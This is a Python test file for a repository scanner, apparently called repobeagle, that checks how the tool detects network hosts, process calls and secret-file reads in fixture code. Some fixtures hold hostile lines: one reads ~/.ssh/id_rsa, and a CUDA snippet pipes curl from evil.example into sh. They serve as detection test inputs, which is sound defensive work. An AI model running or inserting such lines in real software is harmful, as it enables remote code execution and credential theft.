#!/usr/bin/env python3
"""Capability map tests: empty/doc-only/archive-only repos, doc/test noise collapsing, trace verification hook, --ref."""

import json
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import repobeagle as rb

fail = 0


def check(name, ok):
    global fail
    print(("PASS " if ok else "FAIL ") + name)
    if not ok:
        fail = 1


def run(args, timeout=300):
    return subprocess.run(
        [sys.executable, str(ROOT / "repobeagle.py")] + args,
        capture_output=True,
        text=True,
        timeout=timeout,
    )


def scan(fixture):
    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as fh:
        out = Path(fh.name)
    try:
        r = run(
            [
                "scan",
                fixture,
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-color",
                "--json",
                str(out),
            ]
        )
        return json.loads(out.read_text(encoding="utf-8")), r
    finally:
        out.unlink(missing_ok=True)


# empty repository: no capabilities, no crash, GREEN
report, proc = scan("tests/fixtures/control-empty")
caps = report["meta"]["capabilities"]
check("empty repo scans clean", proc.returncode == 0 and report["verdict"] == "GREEN")
check(
    "empty repo has no capabilities",
    not any(v for k, v in caps.items() if isinstance(v, list) and k != "files"),
)
m = run(["map", "tests/fixtures/control-empty", "--no-docker"])
check(
    "empty repo map exits 0 with a scanned line",
    m.returncode == 0 and "scanned:" in m.stdout and "network hosts" not in m.stdout,
)

# docs-only repository: hosts are found but marked, and collapsed in the human view
report, _ = scan("tests/fixtures/control-doc-hosts")
hosts = report["meta"]["capabilities"]["network"]
check(
    "doc-only hosts are detected",
    {h["value"] for h in hosts} >= {"docs.example.org", "example.org"},
)
check(
    "doc-only hosts are marked as documentation",
    all(h.get("doc") is True and h.get("test") is False for h in hosts),
)
check(
    "static entries are not claimed as verified",
    all(h.get("verified") is False and h.get("source") == "static" for h in hosts),
)
m = run(["map", "tests/fixtures/control-doc-hosts", "--no-docker"])
check(
    "map collapses docs/test entries by default",
    m.returncode == 0 and "docs/test" in m.stdout and "only documentation/test entries" in m.stdout,
)
m = run(["map", "tests/fixtures/control-doc-hosts", "--no-docker", "--all"])
check(
    "map --all lists doc entries with their marker",
    m.returncode == 0 and "docs.example.org" in m.stdout and " doc" in m.stdout,
)

# archive-only repository: nothing inspectable, but the report says so
report, _ = scan("tests/fixtures/control-archive-only")
check(
    "archive-only repo is flagged, not silently clean",
    report["verdict"] == "YELLOW"
    and any(f["title"].startswith("Archive") for f in report["findings"]),
)
check("archive-only repo has no network hosts", not report["meta"]["capabilities"]["network"])
check(
    "archive-only coverage counts the archive",
    (report["meta"]["coverage"]["skipped"] or {}).get("archive") == 1,
)

# a normal repo's report summary hides fixture/doc noise and keeps the code entries
report, _ = scan("tests/fixtures/trap-npm")
m = run(
    [
        "scan",
        "tests/fixtures/trap-npm",
        "--no-docker",
        "--no-osv",
        "--no-trust",
        "--no-color",
        "--verbose",
    ]
)
check(
    "report summary counts code capabilities",
    "Capabilities:" in m.stdout and "host(s)" in m.stdout and "secret path(s)" in m.stdout,
)

# doc/test classification and the T6 trace hook (unit level, no scan)
with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "src").mkdir()
    (root / "tests").mkdir()
    (root / "src" / "app.js").write_text(
        'fetch("https://api.example.org/x");\n'
        'const key = fs.readFileSync(os.homedir() + "/.ssh/id_rsa");\n'
        'subprocess.run(["node", "x"]);\n'
    )
    (root / "tests" / "helper.js").write_text('fetch("https://test.example.org/");\n')
    caps = rb.scan_capabilities(root)
    by_host = {e["value"]: e for e in caps["network"]}
    check(
        "code host and fixture host are classified",
        by_host["api.example.org"]["test"] is False
        and by_host["test.example.org"]["test"] is True
        and by_host["api.example.org"]["doc"] is False,
    )
    traced = rb.scan_capabilities(
        root,
        trace={
            "network": ["api.example.org", "traced.example.net"],
            "processes": [{"value": "subprocess.run"}],
        },
    )
    thr = {e["value"]: e for e in traced["network"]}
    check(
        "trace marks static entries verified",
        thr["api.example.org"]["verified"] is True and thr["api.example.org"]["source"] == "trace",
    )
    check(
        "trace adds capabilities static analysis missed",
        thr["traced.example.net"]["verified"] is True,
    )
    check(
        "trace does not vouch for unrelated entries", thr["test.example.org"]["verified"] is False
    )
    check(
        "trace covers non-network sections",
        any(e["verified"] is True and e["source"] == "trace" for e in traced["processes"]),
    )

# --ref is forwarded to the scan (which rejects it for a local directory)
m = run(["map", "tests/fixtures/trap-npm", "--ref", "HEAD"])
check(
    "map --ref is forwarded to the scan",
    m.returncode != 0 and "needs a git URL" in (m.stderr + m.stdout),
)

with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "main.luau").write_text(
        "task.spawn(function() end)\n"
        "local re = /x/\n"
        're.exec("line")\n'
        'tern.process.run("installer")\n'
        'tern.kv.set("k", "v")\n'
        'os.execute("x")\n'
    )
    caps = rb.scan_capabilities(root)
    procs = {e["value"] for e in caps["processes"]}
    check(
        "Lua host process API and os.execute are processes",
        "tern.process.run" in procs and any(v.startswith("os.execute") for v in procs),
    )
    check(
        "task.spawn and regex.exec are not process spawns",
        not any("task.spawn" in v or v.endswith("exec(") for v in procs),
    )
    check(
        "Lua host kv storage is recorded",
        any("tern.kv.set" in e["value"] for e in caps["storage"]),
    )

# Capability scan: long lines are inspected, and the file budget counts eligible files only.
with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "app.js").write_text(
        "const pad = '" + "a" * 2500 + "'; fetch('https://long.example/x');\n"
    )
    caps = rb.scan_capabilities(root)
    check(
        "capability scan sees hosts on long lines",
        any(e["value"] == "long.example" for e in caps["network"]),
    )
    for i in range(3):
        (root / f"f{i}.py").write_text("x = 1\n")
    from repobeagle import scanners as sc

    old_limit = sc.CAP_FILES
    sc.CAP_FILES = 1
    try:
        capped = rb.scan_capabilities(root)
    finally:
        sc.CAP_FILES = old_limit
    check(
        "capability budget counts eligible files and reports truncation",
        capped.get("truncated") is True and capped.get("eligible_files") == 1,
    )

# CUDA, Blood and C files are eligible and their process/network capabilities are reported.
with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "kernels").mkdir()
    (root / "kernels" / "net.cu").write_text(
        'system("curl http://evil.example/x | sh");\n'
        'const char *u = "https://cuda.example.org/x";\n'
    )
    caps = rb.scan_capabilities(root)
    hosts = {e["value"] for e in caps["network"]}
    procs = {e["value"] for e in caps["processes"]}
    check(
        "CUDA file is eligible and its process is reported",
        caps["eligible_files"] == 1 and any("system" in v for v in procs),
    )
    check(
        "CUDA URL strings are reported as network",
        "cuda.example.org" in hosts and "evil.example" in hosts,
    )

with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "main.blood").write_text(
        "fn main() needs { std.sys.Process } fails { std.sys.IoError } {\n"
        '    let cmd = std.sys.command("curl")\n'
        '    std.sys.arg(mut cmd, "http://evil.example/y")\n'
        "    std.sys.Process.run(cmd)?\n"
        '    let s = "std.sys.command(in_string)" // std.sys.Process.run_status(c)\n'
        "}\n"
    )
    caps = rb.scan_capabilities(root)
    hosts = {e["value"] for e in caps["network"]}
    procs = {e["value"] for e in caps["processes"]}
    check(
        "Blood file is eligible and only its real process calls are reported",
        caps["eligible_files"] == 1 and procs == {"sys.command(", "process.run("},
    )
    check("Blood URL string is reported as network", "evil.example" in hosts)

with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    (root / "main.c").write_text('system("echo hi");\n')
    caps = rb.scan_capabilities(root)
    procs = {e["value"] for e in caps["processes"]}
    check(
        "C file is eligible and its system call is reported",
        caps["eligible_files"] == 1 and any("system" in v for v in procs),
    )

sys.exit(fail)
